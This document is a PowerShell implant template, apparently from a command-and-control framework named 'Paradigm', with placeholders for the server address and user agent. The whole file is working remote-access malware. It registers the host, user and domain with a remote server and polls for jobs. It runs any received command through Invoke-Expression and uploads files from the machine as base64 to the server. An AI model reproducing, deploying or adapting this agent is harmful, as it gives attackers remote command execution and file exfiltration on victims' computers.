__PARADIGM_TLS_INIT__
    $server    = "__PARADIGM_SERVER__"
    $sleepTime = 2
    $failCount = 0
    $maxFails  = 5
    $uaHeaders = @{ "User-Agent" = "__PARADIGM_USER_AGENT__" }

    function Invoke-UploadFile($filePath) {

        $bytes    = [System.IO.File]::ReadAllBytes($filePath)
        $b64      = [Convert]::ToBase64String($bytes)
        $baseName = (Get-Item $filePath).Name
        $body  = @{ filename = $baseName; content = $b64 } | ConvertTo-Json -Compress
        Invoke-RestMethod -Uri "$server/upload" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
    }

    function Post-Result($id, $ok, $result) {
        $cwd = (Get-Location).Path
        $body = @{
            id     = $id
            ok     = [bool]$ok
            result = $result
            cwd    = $cwd
        } | ConvertTo-Json -Compress
        Invoke-RestMethod -Uri "$server/outwards" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
    }


    function Register-Agent {

        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName
        $body = @{
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            domain   = $env:USERDOMAIN
            pid      = $PID
            arch     = $arch
            proc     = $proc
            sleep    = $sleepTime
        } | ConvertTo-Json -Compress

        try {
            $resp = Invoke-RestMethod -Uri "$server/register" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
            $script:agentId = $resp.id
            Write-Host "Registered agent with id $agentId"
        }
        catch {
            Write-Warning "Failed to register: $($_.Exception.Message)"
            $script:agentId = $null
        }
    }

    function Check-In {
        $cwd  = (Get-Location).Path
        $arch = if ([Environment]::Is64BitProcess) { "x64" } else { "x86" }
        $proc = (Get-Process -Id $PID).ProcessName
        $body = @{
            id       = $agentId
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            domain   = $env:USERDOMAIN
            pid      = $PID
            cwd      = $cwd
            arch     = $arch
            proc     = $proc
            sleep    = $sleepTime
        } | ConvertTo-Json -Compress

        try {
            Invoke-RestMethod -Uri "$server/checkin" -Method Post -ContentType "application/json" -Body $body -Headers $uaHeaders -ErrorAction Stop
        }
        catch {
            Write-Warning "Check-in failed: $($_.Exception.Message)"
        }
    }

    # --- main ---
    # Retry registration until success
    while (-not $agentId) {
        Register-Agent
        if (-not $agentId) { Start-Sleep -Seconds $sleepTime }
    }

    while ($true) {
        try {
            # Heartbeat
            Check-In

            $resp = Invoke-WebRequest -UseBasicParsing -Uri "$server/inwards?id=$agentId" -Method Get -Headers $uaHeaders -ErrorAction Stop
            $failCount = 0

            if ($resp.StatusCode -eq 204 -or -not $resp.Content) {
                Start-Sleep -Seconds $sleepTime
                continue
            }
            $data = $resp.Content | ConvertFrom-Json

            if ($data.action -eq "re-register") {
                Write-Host "Server requested re-registration..."
                Register-Agent
                Start-Sleep -Seconds $sleepTime
                continue
            }

            $job = $data
            $id  = $job.id
            $op  = $job.op

            Write-Host "Received job $id ($op)"

            $ok = $true
            $result = ""

            # Built-in: change sleep interval
            if ($op -match '^__sleep__\s+([\d.]+)$') {
                $sleepTime = [double]$Matches[1]
                $result = "Sleep interval set to $sleepTime seconds"
                $ok = $true
            }
            elseif ($op -eq '__kill__') {
                $result = "Agent terminated"
                $ok = $true
                try { Post-Result -id $id -ok $ok -result $result } catch {}
                break
            }
            elseif ($op -match '^__upload__\s+(.+)$') {
                $uploadPath = $Matches[1].Trim("'`"")
                try {
                    Invoke-UploadFile $uploadPath
                    $result = "Uploaded: $uploadPath"
                    $ok = $true
                }
                catch {
                    $ok = $false
                    $result = $_.Exception.Message
                }
            }
            else {
                try {
                    $result = Invoke-Expression $op 2>&1 | Out-String -Width 4096
                    $ok = $true
                }
                catch {
                    $ok = $false
                    $result = $_.Exception.Message
                }
            }

            try {
                Post-Result -id $id -ok $ok -result $result
                $failCount = 0
            }
            catch {
                $failCount++
                Write-Warning "Failed to post result ($failCount/$maxFails): $($_.Exception.Message)"
                if ($failCount -ge $maxFails) { break }
            }
        }
        catch {
            $failCount++
            Write-Warning "Server contact failed ($failCount/$maxFails): $($_.Exception.Message)"
            if ($failCount -ge $maxFails) {
                Write-Host "Server unreachable $maxFails times in a row. Exiting."
                break
            }
            Start-Sleep -Seconds 2
        }
    }
